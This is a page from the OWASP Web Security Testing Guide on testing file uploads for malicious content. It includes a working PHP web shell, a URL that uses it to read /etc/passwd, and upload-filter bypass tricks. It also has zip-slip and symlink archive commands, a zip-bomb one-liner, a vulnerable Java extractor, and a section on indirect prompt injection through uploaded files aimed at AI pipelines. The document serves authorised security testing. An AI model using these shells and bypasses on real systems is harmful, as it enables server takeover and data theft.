# Upload of Malicious Files

|ID          |
|------------|
|WSTG-BUSL-09|

## Summary

Many application’s business processes allow users to upload data to them. Although input validation is widely understood for text-based input fields, it is more complicated to implement when files are accepted. Although many sites implement simple restrictions based on a list of permitted (or blocked) extensions, this is not sufficient to prevent attackers from uploading legitimate file types that have malicious contents.

Vulnerabilities related to the uploading of malicious files is unique in that these "malicious" files can easily be rejected through including business logic that will scan files during the upload process and reject those perceived as malicious. Additionally, this is different from uploading unexpected files in that while the file type may be accepted the file may still be malicious to the system.

Finally, "malicious" means different things to different systems, for example malicious files that may exploit SQL server vulnerabilities may not be considered as "malicious" in an environment using a NoSQL data store.

The application may allow the upload of malicious files that include exploits or shellcode without submitting them to malicious file scanning. Malicious files could be detected and stopped at various points of the application architecture such as: Intrusion Detection/Prevention System, application server anti-virus software or anti-virus scanning by application as files are uploaded (perhaps offloading the scanning using SCAP).

### Executable Upload to a Blog or Forum

A common example of this vulnerability is an application such as a blog or forum that allows users to upload images and other media files. While these are considered safe, if an attacker is able to upload executable code (such as a PHP script), this could allow them to execute operating system commands, read and modify information in the filesystem, access the back-end database and fully compromise the server.

## Test Objectives

- Identify the file upload functionality.
- Review the project documentation to identify what file types are considered acceptable, and what types would be considered dangerous or malicious.
    - If documentation is not available then consider what would be appropriate based on the purpose of the application.
- Determine how the uploaded files are processed.
- Obtain or create a set of malicious files for testing.
- Try to upload the malicious files to the application and determine whether it is accepted and processed.

## How to Test

### Malicious File Types

The simplest checks that an application can do are to determine that only trusted types of files can be uploaded.

#### Web Shells

If the server is configured to execute code, then it may be possible to obtain command execution on the server by uploading a file known as a web shell, which allows you to execute arbitrary code or operating system commands. In order for this attack to be successful, the file needs to be uploaded inside the webroot, and the server must be configured to execute the code.

Uploading this kind of shell onto an internet facing server is dangerous, because it allows anyone who knows (or guesses) the location of the shell to execute code on the server. A number of techniques can be used to protect the shell from unauthorised access, such as:

- Uploading the shell with a randomly generated name.
- Password protecting the shell.
- Implementing IP based restrictions on the shell.

> Note: Remember to remove the shell when you are done.

The example below shows a simple PHP based shell, that executes operating system commands passed to it in a GET parameter, and can only be accessed from a specific IP address:

```php
<?php
    if ($_SERVER['REMOTE_ADDR'] === "FIXME") { // Set your IP address here
        if(isset($_REQUEST['cmd'])){
            $cmd = ($_REQUEST['cmd']);
            echo "<pre>\n";
            system($cmd);
            echo "</pre>";
        }
    }
?>
```

Once the shell is uploaded (with a random name), you can execute operating system commands by passing them in the `cmd` GET parameter:

`https://example.org/7sna8uuorvcx3x4fx.php?cmd=cat+/etc/passwd`

#### Filter Evasion

The first step is to determine what the filters are allowing or blocking, and where they are implemented. If the restrictions are performed on the client-side using JavaScript, then they can be trivially bypassed with an intercepting proxy.

If the filtering is performed on the server-side, then various techniques can be attempted to bypass it, including:

- Change the value of `Content-Type` as `image/jpeg` in HTTP request.
- Change the extensions to a less common extension that the server still runs as code, such as `file.phtml`, `file.php5`, `file.phar` or `file.pht` for PHP, `file.jspx` or `file.jsp` for Java, `file.aspx`, `file.ashx`, `file.asmx` or `file.cshtml` for ASP.NET, and `file.shtml` for server-side includes.
- Use double extensions such as `file.jpg.php` or `file.png.php`. For this to work properly, you must first understand how the web server handles files with multiple extensions. For instance, in certain scenario, the web server may only check if `.jpg` or `.png` is part of the file's extension which may allow attackers to bypass file extension filter.
- Change the [file signature](https://en.wikipedia.org/wiki/List_of_file_signatures) or magic byte of the uploaded file.
- Change the capitalisation of the extension, such as `file.PhP` or `file.AspX`
- If the request includes multiple filenames, change them to different values.
- Using special trailing characters such as spaces or dots (`file.php.`, `file.aspx...`), which Windows strips from filenames, or a semicolon (`file.asp;.jpg`), which older IIS versions cut the name at. Null bytes (`file.php%00.jpg`) only truncate the name in legacy runtimes such as PHP before 5.3.4, but are still worth a try on older stacks.
- When Nginx passes every path ending in `.php` to PHP-FPM, requesting an uploaded image as `/uploads/test.jpg/x.php` may run `test.jpg` as PHP. This needs `cgi.fix_pathinfo=1` and a PHP-FPM pool whose `security.limit_extensions` has been widened beyond `.php`, so it mostly affects older or customized setups.
- Upload an `.htaccess` file with the following content: `AddType application/x-httpd-php .png`. This will cause the Apache server to execute `.png` images as if they were `.php` resources.
- On IIS, upload a `web.config` file. A `web.config` placed in a directory can change how the server handles files in that directory, for example by adding a handler mapping that executes a permitted extension as server-side code.
- On PHP servers running as CGI or FastCGI (such as PHP-FPM), upload a `.user.ini` file containing `auto_prepend_file=image.png`. If the directory also contains a PHP script, the uploaded image will be included and executed before that script runs.
- Embed code in the file's metadata so that it still passes content checks. For example, `exiftool -Comment='<?php phpinfo(); ?>' image.jpg` adds a harmless PHP proof of execution to a valid JPEG. The code runs if the server later processes the file as code, such as through one of the configuration changes above or a [File Inclusion](../11-Injection/05.1-File_Inclusion.md) vulnerability.

In some situations, you may need to combine the different filter evasion techniques discussed above in order to successfully bypass server-side filters.

### Malicious File Contents

Once the file type has been validated, it is important to also ensure that the contents of the file are safe. This is significantly harder to do, as the steps required will vary depending on the types of file that are permitted.

#### Malware

Applications should generally scan uploaded files with anti-malware software to ensure that they do not contain anything malicious. The easiest way to test for this is using the [EICAR test file](https://www.eicar.org/download-anti-malware-testfile/), which is an safe file that is flagged as malicious by all anti-malware software.

Depending on the type of application, it may be necessary to test for other dangerous file types, such as Office documents containing malicious macros. Tools such as the [Metasploit Framework](https://github.com/rapid7/metasploit-framework) and the [Social Engineer Toolkit (SET)](https://github.com/trustedsec/social-engineer-toolkit) can be used to generate malicious files for various formats.

When this file is uploaded, it should be detected and quarantined or deleted by the application. Depending on how the application processes the file, it may not be obvious whether this has taken place.

#### Archive Directory Traversal

If the application extracts archives (such as ZIP files), then it may be possible to write to unintended locations using directory traversal. This can be exploited by uploading a malicious ZIP file that contains paths that traverse the file system using sequences such as `..\..\..\..\shell.php`. This technique is discussed further in the [snyk advisory](https://security.snyk.io/research/zip-slip-vulnerability).

A test against Archive Directory Traversal should include two parts:

1. A malicious archive that breaks out of the target directory when extracted. This malicious archive should contain two files: a `base` file, extracted into the target directory, and a `traversed` file that attempts to navigate up the directory tree to hit the root folder - adding a file into the `tmp` directory. A malicious path will contain many levels of `../` (i.e., `../../../../../../../../tmp/traversed`) to stand a better chance of reaching the root directory. Once the attack is successful, the tester can find `/tmp/traversed` to be created on the webserver through the ZIP slip attack.
2. Logic that extracts compressed files either using custom code or a library. Archive Directory Traversal vulnerabilities exist when the extraction functionality doesn’t validate file paths in the archive. The example below shows a vulnerable implementation in Java:

```java
ZipFile zip = new ZipFile(uploadedFile);
Enumeration<? extends ZipEntry> entries = zip.entries();

while (entries.hasMoreElements()) {
    ZipEntry e = entries.nextElement();
    File f = new File(destinationDir, e.getName());
    InputStream input = zip.getInputStream(e);
    Files.copy(input, f.toPath());
}
```

Follow the steps below to create a ZIP file that can abuse the vulnerable code above once its uploaded to the web server:

```bash
# Create a base file
echo 'base' > base
# Create a traversed file
echo 'traversed' > /tmp/traversed
# Compress the files
# (more directory levels might be required based on the system being targeted)
zip test.zip base ../../../../../../../../tmp/traversed
# Remove the local copy, so that it is not mistaken for the extracted file
rm /tmp/traversed
# Verify that the stored path keeps its ../ components
# (unzip skips them when it extracts, so use the vulnerable code above to test the extraction)
unzip -l test.zip
```

#### Archive Symlink Attacks

If the application extracts archive files (such as ZIP or TAR), it is important to verify how symbolic links contained within the archive are handled. Unlike Archive Directory Traversal (ZIP Slip), this technique does not rely on `../` path traversal sequences.

An attacker can craft an archive containing a symbolic link that points to a sensitive file on the server (for example `/etc/passwd`). If the extraction process preserves symbolic links without validation, and the application later processes or exposes the extracted files, this may result in unintended access to sensitive system files.

For example, a malicious archive may contain: `link.txt -> /etc/passwd`

If the back end extracts this archive without validating or rejecting symbolic links, and the application reads `link.txt`, it may inadvertently disclose the contents of `/etc/passwd`.

##### How to Test

1. Create a symbolic link: `ln -s /etc/passwd link.txt`
1. Create an archive: `tar -czf malicious.tar.gz link.txt`
1. Upload the archive to the application.
1. Check:
   - Is the symbolic link extracted?
   - Does the application follow the link?
   - Can sensitive file contents be accessed?

##### Impact

- Arbitrary file read
- Disclosure of sensitive information

#### ZIP Bombs

A [ZIP bomb](https://en.wikipedia.org/wiki/zip_bomb) (more generally known as a decompression bomb) is an archive file that contains a large volume of data. It's intended to cause a denial of service by exhausting the disk space or memory of the target system that tries to extract the archive. Although the ZIP format is the most used example for this, other formats are also affected, including gzip (which is frequently used to compress data in transit).

At its simplest level, a ZIP bomb can be created by compressing a large file consisting of a single character. The example below shows how to create a 1MB file that will decompress to 1GB:

```bash
dd if=/dev/zero bs=1M count=1024 | zip -9 > bomb.zip
```

There are a number of methods that can be used to achieve much higher compression ratios, including multiple levels of compression, [abusing the ZIP format](https://www.bamsoftware.com/hacks/zipbomb/) and [quines](https://research.swtch.com/zip) (which are archives that contain a copy of themselves, causing infinite recursion).

A successful ZIP bomb attack will result in a denial of service, and can also lead to increased costs if an auto-scaling cloud platform is used.

> Note: Do not carry out this kind of attack unless you have considered these risks and have written approval to do so.

#### XML Files

XML files have a number of potential vulnerabilities such as XML eXternal Entities (XXE) and denial of service attacks such as the [billion laughs attack](https://en.wikipedia.org/wiki/Billion_laughs_attack).

These are discussed further in the [XML Injection](../11-Injection/10-XML_Injection.md) guide.

#### Other File Formats

Many other file formats also have specific security concerns that need to be taken into account, such as:

- Image files must be checked for maximum pixel/frame size.
- SVG images are XML documents and can contain JavaScript. Scripts do not run when an SVG is displayed through an `<img>` tag or as a CSS background, but they do when the file is opened directly or embedded as a document (for example with `<object>`, `<embed>`, or `<iframe>`). If the application serves uploaded SVGs from its own origin as `image/svg+xml`, open the uploaded file's URL directly to check for stored XSS. SVGs can also be used for XXE attacks if the server parses them.
- HTML and XHTML files can lead to stored XSS in the same way if they are served inline from the application's origin. See [Upload of Unexpected File Types](08-Upload_of_Unexpected_File_Types.md).
- Polyglot files are valid in more than one format, such as a GIF image that is also valid JavaScript. Browsers refuse to execute a script served with an image MIME type such as `image/gif`, so this only works if the server returns the uploaded file with a type the browser accepts for scripts (with `X-Content-Type-Options: nosniff`, a JavaScript MIME type), and if there is a separate injection point that can load it with a `<script>` tag. When both are true, the polyglot can bypass a Content Security Policy that allows scripts from the application's own origin.
- CSV files may allow [CSV injection attacks](https://community.owasp.org/attacks/CSV_Injection).
- Office files may contain malicious macros or PowerShell code.
- PDFs may contain malicious JavaScript.

The permitted file formats should be carefully reviewed for potentially dangerous functionality, and where possible attempts should be made to exploit this during testing.

#### Files Processed by AI Pipelines

Standard upload defenses, such as extension allowlists, magic-byte validation, and anti-malware scanning, verify that a file is structurally valid and free of known malware. However, when a web application extracts text, Optical Character Recognition (OCR) content, or metadata from uploaded files (such as PDF or DOCX resumes, invoices, or support attachments) and passes it to an Artificial Intelligence (AI) component for summarization or indexing, a structurally benign file can still carry payloads that manipulate downstream web application behavior.

Depending on how the application consumes the AI output, an uploaded file containing embedded instructions (indirect prompt injection, covered in the OWASP AI Testing Guide under [AITG-APP-02](https://github.com/OWASP/www-project-ai-testing-guide/blob/main/Document/content/tests/AITG-APP-02_Testing_for_Indirect_Prompt_Injection.md)) can trigger classic web vulnerabilities:

- Downstream injection: Causing the AI pipeline to generate unsanitized HTML or Markdown stored and rendered in staff or administrative dashboards (see [Stored Cross Site Scripting](../15-Client-side/01.2-Stored_Cross_Site_Scripting.md)).
- Outbound requests: Directing an AI pipeline or document processor with browsing or link-fetching capabilities to request internal or attacker-controlled URLs (see [Server-Side Request Forgery](../11-Injection/23-Server-Side_Request_Forgery.md)).

To test for this condition:

1. Identify file upload endpoints whose contents are parsed, summarized, or evaluated by an AI feature rather than merely stored for download.
2. Prepare a structurally valid file of an allowed type (such as a PDF or DOCX) containing test instructions in the document body, visually hidden text (such as white text on a white background), or document metadata (for example, PDF `Author` or `Subject` fields set with `exiftool`).
3. Upload the file and verify whether it passes standard upload filters and renders unescaped output in a web view or triggers an outbound request to a controlled endpoint.

### Source Code Review

When there is file upload feature supported, the following API/methods are common to be found in the source code.

- Java: `new file`, `import`, `upload`, `getFileName`, `Download`, `getOutputString`
- C/C++: `open`, `fopen`
- PHP: `move_uploaded_file()`, `Readfile`, `file_put_contents()`, `file()`, `parse_ini_file()`, `copy()`, `fopen()`, `include()`, `require()`

## Related Test Cases

- [Review Old Backup and Unreferenced Files for Sensitive Information](../06-Configuration_and_Deployment_Management/03-Review_Old_Backup_and_Unreferenced_Files_for_Sensitive_Information.md)
- [XML Injection](../11-Injection/10-XML_Injection.md)
- [Upload of Unexpected File Types](08-Upload_of_Unexpected_File_Types.md)

## Remediation

Fully protecting against malicious file upload can be complex, and the exact steps required will vary depending on the types of files that are uploaded, and how the files are processed or parsed on the server. This is discussed more fully in the [File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html).

## Tools

- Metasploit's payload generation functionality
- Intercepting proxy
- [Upload Scanner](https://portswigger.net/bappstore/b2244cbb6953442cb3c82fa0a0d908fa) Burp Suite extension
- [ExifTool](https://exiftool.org/) for reading and writing file metadata

## References

- [OWASP - File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [OWASP - Unrestricted File Upload](https://community.owasp.org/vulnerabilities/Unrestricted_File_Upload)
- [Why File Upload Forms are a Major Security Threat](https://www.acunetix.com/websitesecurity/upload-forms-threat/)
- [8 Basic Rules to Implement Secure File Uploads](https://www.sans.org/blog/8-basic-rules-to-implement-secure-file-uploads)
- [Stop people uploading malicious PHP files via forms](https://stackoverflow.com/questions/602539/stop-people-uploading-malicious-php-files-via-forms)
- [How to Tell if a File is Malicious](https://web.archive.org/web/20210710090809/https://www.techsupportalert.com/content/how-tell-if-file-malicious.htm)
- [CWE-434: Unrestricted Upload of File with Dangerous Type](https://cwe.mitre.org/data/definitions/434.html)
- [Implementing Secure File Upload](https://infosecauditor.wordpress.com/tag/malicious-file-upload/)
- [Metasploit Generating Payloads](https://www.offsec.com/metasploit-unleashed/generating-payloads/)
- [List of file signatures](https://en.wikipedia.org/wiki/List_of_file_signatures)
- [OWASP Top 10 for Large Language Model Applications (LLM01: Prompt Injection)](https://owasp.org/www-project-top-10-for-large-language-model-applications/)
- [OWASP LLM Prompt Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html)
- [Greshake et al.: "Not what you've signed up for: Compromising Real-World LLM-Integrated Applications with Indirect Prompt Injection"](https://arxiv.org/abs/2302.12173)
- [OWASP AI Testing Guide](https://owasp.org/projects/ai-testing-guide)
